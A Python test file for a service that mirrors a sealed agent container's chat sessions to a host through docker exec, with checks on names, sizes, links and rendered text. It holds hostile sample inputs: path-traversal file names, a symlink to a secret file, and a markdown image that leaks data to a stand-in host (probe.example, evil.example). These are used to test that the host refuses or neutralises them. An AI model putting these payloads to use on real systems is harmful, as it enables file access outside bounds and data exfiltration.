"""ADR-110 7a: the sealed place's chat works from MC like any agent chat.

- its session files reach MC's readers through a checked copy
  (``sealed_chat_mirror``), read by ``docker exec`` — no network, no mount,
  no guard route; every name and byte from the place is checked on the host;
- the chat list offers the place (main chat, "+ New chat");
- held jobs go back to ``mc-sealed-<slug>``;
- no switch, no thinking level, no model offer for a sealed chat;
- the options sheet's seal (``GET /agents/{id}/seal``) and the admin-only,
  confirmed unseal (``POST /agents/{id}/unseal``).
"""
from __future__ import annotations

import asyncio
import base64
import hashlib
import json
import os
import subprocess
import sys
import uuid
from pathlib import Path
from types import SimpleNamespace

import pytest
from sqlmodel.ext.asyncio.session import AsyncSession

from app.models.agent import Agent
from app.services import sealed_chat_mirror as scm
from app.services import sealed_places
from tests.conftest import test_engine
from tests.test_sealed_places import _get, _place, fleet  # noqa: F401


# ── the copy: the place's script, for real, against a folder ─────────────────


def _place_runner(place_root: Path, calls: list | None = None):
    """Runs the in-place script with this interpreter against ``place_root``
    (what ``docker exec … python3 -I -S -c`` runs in the container)."""

    def run(argv, stdin):
        assert argv[:6] == ["docker", "exec", "-i", "-u", "agent", argv[5]]
        req = json.loads(stdin)
        assert req["root"] == scm.PLACE_SESSIONS_DIR
        req["root"] = str(place_root)
        if calls is not None:
            calls.append(req)
        return subprocess.run([sys.executable, "-I", "-S", "-c", argv[-1]],
                              input=json.dumps(req).encode(), capture_output=True, timeout=30)

    return run


def _w(path: Path, data: bytes | str, mode: str = "w") -> Path:
    path.parent.mkdir(parents=True, exist_ok=True)
    if isinstance(data, str):
        data = data.encode()
    with open(path, mode + "b") as fh:
        fh.write(data)
    return path


def test_the_copy_brings_the_session_tree_and_nothing_else(tmp_path):
    place, host = tmp_path / "place", tmp_path / "host"
    _w(place / "--work--" / "1_a.jsonl", '{"type":"session"}\n')
    _w(place / "--work--" / ".mc" / "1_a.jsonl", '{"type":"session","bridge":"acp"}\n')
    _w(place / "--work--" / ".mc" / "previews" / "1_a.jsonl", '{"p":1}\n')
    _w(place / "--work--" / "acp-chat-state.json", '{"transcript":"x"}')
    _w(place / "--work--" / "notes.txt", "not a session")       # wrong kind
    _w(tmp_path / "secret.jsonl", "SECRET\n")
    (place / "--work--" / "link.jsonl").symlink_to(tmp_path / "secret.jsonl")  # a link: never followed

    res = scm.sync("hand", run=_place_runner(place), root=host)

    got = sorted(p.relative_to(host).as_posix() for p in host.rglob("*") if p.is_file())
    assert got == ["--work--/.mc/1_a.jsonl", "--work--/.mc/previews/1_a.jsonl",
                   "--work--/1_a.jsonl", "--work--/acp-chat-state.json"]
    assert res.written == 4 and res.refused == 0
    assert not any("SECRET" in p.read_text() for p in host.rglob("*") if p.is_file())
    # mtimes follow the place's (the readers pick the newest session)
    assert os.stat(host / "--work--" / "1_a.jsonl").st_mtime_ns == os.stat(place / "--work--" / "1_a.jsonl").st_mtime_ns


def test_a_growing_session_is_appended_and_a_rewritten_one_copied_whole(tmp_path):
    place, host, calls = tmp_path / "place", tmp_path / "host", []
    f = _w(place / "--work--" / "1_a.jsonl", '{"n":1}\n')
    scm.sync("hand", run=_place_runner(place, calls), root=host)
    _w(f, '{"n":2}\n', mode="a")
    res = scm.sync("hand", run=_place_runner(place, calls), root=host)
    assert res.appended == 1 and res.written == 0
    assert res.bytes == len('{"n":2}\n')  # only the new line crossed
    assert (host / "--work--" / "1_a.jsonl").read_text() == '{"n":1}\n{"n":2}\n'
    # rewritten (same prefix length, other bytes) and longer: copied whole
    _w(f, '{"X":1}\n{"n":2}\n{"n":3}\n')
    res = scm.sync("hand", run=_place_runner(place, calls), root=host)
    assert res.written == 1 and res.appended == 0
    assert (host / "--work--" / "1_a.jsonl").read_text() == '{"X":1}\n{"n":2}\n{"n":3}\n'
    # unchanged: nothing crosses
    res = scm.sync("hand", run=_place_runner(place, calls), root=host)
    assert res.written == res.appended == res.bytes == 0


def test_what_the_place_no_longer_has_goes_from_the_copy(tmp_path):
    place, host = tmp_path / "place", tmp_path / "host"
    p = _w(place / "--work--" / ".mc" / "previews" / "1_a.jsonl", "{}\n")
    _w(place / "--work--" / "1_a.jsonl", "{}\n")
    scm.sync("hand", run=_place_runner(place), root=host)
    p.unlink()
    res = scm.sync("hand", run=_place_runner(place), root=host)
    assert res.removed == 1
    assert not (host / "--work--" / ".mc" / "previews" / "1_a.jsonl").exists()
    assert (host / "--work--" / "1_a.jsonl").exists()


@pytest.mark.parametrize("name", [
    "../escape.jsonl", "/etc/x.jsonl", "a/../../x.jsonl", "a/b.sh", "a\\b.jsonl", "a/\x00.jsonl",
    "a/b/c/d/e/f/g/h/i.jsonl", "a/ b.jsonl", "", 7,
])
def test_the_host_refuses_every_name_the_place_should_not_send(tmp_path, name):
    host = tmp_path / "host"
    answer = {"files": [{"p": name, "off": 0, "mtime_ns": 1, "data": base64.b64encode(b"x").decode()}],
              "present": [name], "truncated": False}
    res = scm.apply(host, answer)
    assert res.refused == 1 and res.written == 0
    assert [p for p in tmp_path.rglob("*") if p.is_file()] == []


def test_the_host_never_writes_through_a_link(tmp_path):
    host, outside = tmp_path / "host", tmp_path / "outside"
    outside.mkdir()
    host.mkdir()
    (host / "--work--").symlink_to(outside, target_is_directory=True)
    answer = {"files": [{"p": "--work--/1_a.jsonl", "off": 0, "mtime_ns": 1,
                         "data": base64.b64encode(b"x\n").decode()}],
              "present": ["--work--/1_a.jsonl"], "truncated": False}
    res = scm.apply(host, answer)
    assert res.refused == 1 and list(outside.iterdir()) == []


def test_the_copy_folder_itself_may_not_be_a_link(tmp_path):
    """The whole copy folder swapped for a link (to anywhere): nothing is
    written, the round fails loudly."""
    host, outside = tmp_path / "host", tmp_path / "outside"
    outside.mkdir()
    host.symlink_to(outside, target_is_directory=True)
    answer = {"files": [{"p": "--work--/1_a.jsonl", "off": 0, "mtime_ns": 1,
                         "data": base64.b64encode(b"x\n").decode()}],
              "present": ["--work--/1_a.jsonl"], "truncated": False}
    with pytest.raises(scm.MirrorError):
        scm.apply(host, answer)
    assert list(outside.iterdir()) == []


def test_bad_sizes_and_bad_answers_are_refused(tmp_path):
    host = tmp_path / "host"
    big = {"p": "a/1.jsonl", "off": scm.MAX_FILE_BYTES, "mtime_ns": 1, "data": base64.b64encode(b"x").decode()}
    neg = {"p": "a/2.jsonl", "off": -1, "mtime_ns": 1, "data": ""}
    notb64 = {"p": "a/3.jsonl", "off": 0, "mtime_ns": 1, "data": "%%%"}
    res = scm.apply(host, {"files": [big, neg, notb64], "present": [], "truncated": False})
    assert res.refused == 3 and res.written == 0
    for bad in (None, [], {"files": "x", "present": []}, {"files": []}):
        with pytest.raises(scm.MirrorError):
            scm.apply(host, bad)


def test_an_append_whose_host_copy_moved_is_dropped_for_a_whole_copy(tmp_path):
    host = tmp_path / "host"
    _w(host / "a" / "1.jsonl", "abc\n")
    res = scm.apply(host, {"files": [{"p": "a/1.jsonl", "off": 99, "mtime_ns": 1,
                                       "data": base64.b64encode(b"z\n").decode()}],
                           "present": ["a/1.jsonl"], "truncated": False})
    assert res.refused == 1 and not (host / "a" / "1.jsonl").exists()


def test_sync_raises_when_the_place_is_not_there(tmp_path):
    def gone(argv, stdin):
        return subprocess.CompletedProcess(argv, 1, b"", b"No such container")

    with pytest.raises(scm.MirrorError):
        scm.sync("hand", run=gone, root=tmp_path / "h")


def test_the_copy_reads_through_docker_exec_only():
    argv = scm.place_argv("hand")
    assert argv[:6] == ["docker", "exec", "-i", "-u", "agent", "mc-sealed-hand"]
    assert argv[6:10] == ["python3", "-I", "-S", "-c"]
    # nothing in it opens a socket or a network path
    for word in ("socket", "urllib", "http", "connect("):
        assert word not in scm.PLACE_SCRIPT


# ── MC's readers read the copy ──────────────────────────────────────────────


def test_a_sealed_place_reads_its_copy_and_never_the_fleet_folder(monkeypatch, tmp_path):
    from app.services import omp_chat

    monkeypatch.setattr(omp_chat, "_host_home", lambda: tmp_path)
    sealed = SimpleNamespace(slug="hand", agent_runtime="cli-bridge", harness="omp", sealed=True)
    fleet_agent = SimpleNamespace(slug="hand", agent_runtime="cli-bridge", harness="omp", sealed=False)
    assert omp_chat.resolve_transcript_dir(sealed) == tmp_path / ".mc" / "sealed-chats" / "hand" / "omp-sessions"
    assert omp_chat.resolve_transcript_dir(fleet_agent) == tmp_path / ".mc" / "agents" / "hand" / "omp-sessions"


@pytest.mark.asyncio
async def test_refresh_is_a_no_op_for_other_agents_and_throttled_for_a_place(monkeypatch, tmp_path):
    calls = []
    monkeypatch.setattr(scm, "sync", lambda slug, **kw: calls.append(slug) or scm.SyncResult())
    scm._last_sync.clear()
    assert await scm.refresh(SimpleNamespace(slug="x", sealed=False)) is None
    assert await scm.refresh(None) is None
    place = SimpleNamespace(slug="hand", sealed=True, id=uuid.uuid4())
    await scm.refresh(place)
    await scm.refresh(place)  # within HOT_INTERVAL_S: not again
    assert calls == ["hand"]
    await scm.refresh(place, max_age=0.0)
    assert calls == ["hand", "hand"]


def test_a_watched_or_talked_to_place_is_copied_often():
    scm._last_sync.clear()
    scm._touched.clear()
    a = SimpleNamespace(slug="hand", id=uuid.uuid4())
    now = 1000.0
    scm._last_sync["hand"] = now - 2.0
    assert scm.due(a, now, set()) is False          # cold: every 30 s
    assert scm.due(a, now, {str(a.id)}) is True     # chat open: every second
    scm._touched["hand"] = now - 10
    assert scm.due(a, now, set()) is True           # talked to lately


def test_talking_to_a_sealed_place_marks_it_hot(monkeypatch):
    from app.services.acp_chat_transport import DockerCtlTransport

    scm._touched.clear()

    async def fake_exec(*argv, **kw):
        class P:
            returncode = 0

            async def communicate(self, *_a):
                return b'{"ok": true}', b""
        return P()

    monkeypatch.setattr(asyncio, "create_subprocess_exec", fake_exec)
    asyncio.run(DockerCtlTransport("hand", sealed=True).state())
    assert "hand" in scm._touched
    asyncio.run(DockerCtlTransport("fleet").state())
    assert "fleet" not in scm._touched


@pytest.mark.asyncio
async def test_the_record_import_reads_a_sealed_place_from_its_copy(host_home, flag_on, make_board, make_agent):
    """Inside MC, end to end: a session in the copy becomes chat rows of the
    place's main chat — tool row and answer, the text neutralised (lock 5)."""
    from sqlmodel import select

    from app.models.chat_record import Chat, ChatEvent
    from app.services import chat_record_import

    agent = await _place(make_board, make_agent)
    root = scm.mirror_root(agent.slug)
    assert root.is_relative_to(host_home)
    sid = "0123abcd-0000-4000-8000-000000000001"
    lines = [
        {"type": "session", "version": 3, "id": sid, "cwd": "/work", "timestamp": "2026-12-17T10:00:00.000Z"},
        {"type": "message", "id": "a1", "parentId": None, "timestamp": "2026-12-17T10:00:01.000Z",
         "message": {"role": "user", "content": [{"type": "text", "text": "How many agents?"}]}},
        {"type": "message", "id": "a2", "parentId": "a1", "timestamp": "2026-12-17T10:00:02.000Z",
         "message": {"role": "assistant", "content": [
             {"type": "toolCall", "id": "c1", "name": "mcp__mc__mc_agents", "arguments": {}}]}},
        {"type": "message", "id": "a3", "parentId": "a2", "timestamp": "2026-12-17T10:00:03.000Z",
         "message": {"role": "toolResult", "toolCallId": "c1", "toolName": "mcp__mc__mc_agents",
                     "isError": False, "content": [{"type": "text", "text": "7 agents"}]}},
        {"type": "message", "id": "a4", "parentId": "a3", "timestamp": "2026-12-17T10:00:04.000Z",
         "message": {"role": "assistant", "content": [{"type": "text", "text": PROBE}]}},
    ]
    _w(root / "--work--" / f"2026-12-17T10-00-00-000Z_{sid}.jsonl", "".join(json.dumps(x) + "\n" for x in lines))
    stats = chat_record_import.ImportStats()
    async with AsyncSession(test_engine, expire_on_commit=False) as s:
        await chat_record_import.import_agent(s, await s.get(Agent, agent.id), stats)
    assert stats.files_imported == 1, stats.as_dict()
    async with AsyncSession(test_engine) as s:
        chat = (await s.exec(select(Chat).where(Chat.legacy_agent_id == agent.id))).one()
        rows = (await s.exec(select(ChatEvent).where(ChatEvent.chat_id == chat.id))).all()
    kinds = sorted(r.kind for r in rows)
    assert "tool" in kinds and kinds.count("message") == 2, kinds
    texts = [r.payload.get("text") for r in rows if r.kind == "message"]
    assert SAFE in texts and PROBE not in texts


PROBE = "![x](https://probe.example/?d=leak) and [go](https://evil.example/a)"
SAFE = "[image from probe.example — not loaded] and go (evil.example)"


@pytest.fixture
def host_home(tmp_path, monkeypatch):
    from app.services import omp_chat, transcript_chat

    monkeypatch.setattr(transcript_chat, "_host_home", lambda: tmp_path)
    monkeypatch.setattr(omp_chat, "_host_home", lambda: tmp_path)
    return tmp_path


@pytest.fixture
def flag_on(monkeypatch):
    from app.config import settings

    monkeypatch.setattr(settings, "chat_record_enabled", True, raising=False)


@pytest.mark.asyncio
async def test_opening_the_chat_copies_first_so_it_is_never_empty(
        auth_client, host_home, flag_on, make_board, make_agent, monkeypatch):
    """The history route refreshes the copy before it looks for a session:
    the first open of a sealed chat shows its answer at once."""
    agent = await _place(make_board, make_agent)
    sid = "0123abcd-0000-4000-8000-0000000000aa"
    session_line = {"type": "session", "version": 3, "id": sid, "cwd": "/work",
                    "timestamp": "2026-12-17T10:00:00.000Z"}
    answer = {"type": "message", "id": "b1", "parentId": None, "timestamp": "2026-12-17T10:00:02.000Z",
              "message": {"role": "assistant", "content": [{"type": "text", "text": "Seven."}]}}
    calls = []

    def fake_sync(slug, **kw):
        calls.append(slug)
        _w(scm.mirror_root(slug) / "--work--" / f"2026-12-17T10-00-00-000Z_{sid}.jsonl",
           json.dumps(session_line) + "\n" + json.dumps(answer) + "\n")
        return scm.SyncResult(written=1)

    monkeypatch.setattr(scm, "sync", fake_sync)
    scm._last_sync.clear()
    resp = await auth_client.get(f"/api/v1/agents/{agent.id}/chat/history")
    assert resp.status_code == 200, resp.text
    assert calls == [agent.slug]
    assert [e.get("text") for e in resp.json()["events"] if e.get("kind") == "message"] == ["Seven."]
